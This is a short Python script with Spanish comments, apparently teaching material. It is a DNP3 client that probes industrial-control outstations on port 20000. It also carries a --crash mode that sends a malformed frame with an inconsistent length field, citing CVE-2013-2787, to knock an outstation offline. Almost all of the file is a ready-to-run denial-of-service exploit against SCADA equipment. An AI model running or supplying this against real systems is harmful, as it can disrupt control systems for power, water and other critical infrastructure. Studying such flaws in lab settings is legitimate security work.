#!/usr/bin/env python3
"""
Cliente DNP3 didactico para identificar outstation y disparar
explotacion de fragmentation (CVE-2013-2787).

Uso:
  dnp3-client.py <ip>                         -> probe normal (link layer)
  dnp3-client.py <ip> --crash                 -> envia paquete con length
                                                 inconsistente (CVE-2013-2787)
"""
import socket
import sys


def probe(ip: str, port: int = 20000):
    pkt = bytes([0x05, 0x64, 0x05, 0xC9, 0x01, 0x00, 0x04, 0x00, 0x00, 0x00])
    with socket.create_connection((ip, port), timeout=3) as s:
        s.sendall(pkt)
        try:
            resp = s.recv(4096)
            if not resp:
                print("(sin respuesta) puerto abierto pero outstation no contesto")
                return
            print(f"[+] respuesta {len(resp)} bytes:", resp[:32].hex())
            if resp[:2] == b"\x05\x64":
                print("    cabecera DNP3 valida (start=0x0564)")
        except socket.timeout:
            print("(timeout) puerto abierto pero sin respuesta DNP3")


def crash(ip: str, port: int = 20000):
    # Length declarado = 100, datos reales = 5  -> CVE-2013-2787
    pkt = bytes([0x05, 0x64, 100, 0xC9, 0x01, 0x00, 0x04, 0x00, 0x00, 0x00])
    with socket.create_connection((ip, port), timeout=3) as s:
        s.sendall(pkt)
        print("[!] enviado fragmento mal formado (length=100, real=5)")
        try:
            print("    respuesta:", s.recv(64))
        except socket.timeout:
            print("    sin respuesta (outstation puede estar caida)")


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    ip = sys.argv[1]
    if "--crash" in sys.argv:
        crash(ip)
    else:
        probe(ip)


if __name__ == "__main__":
    main()
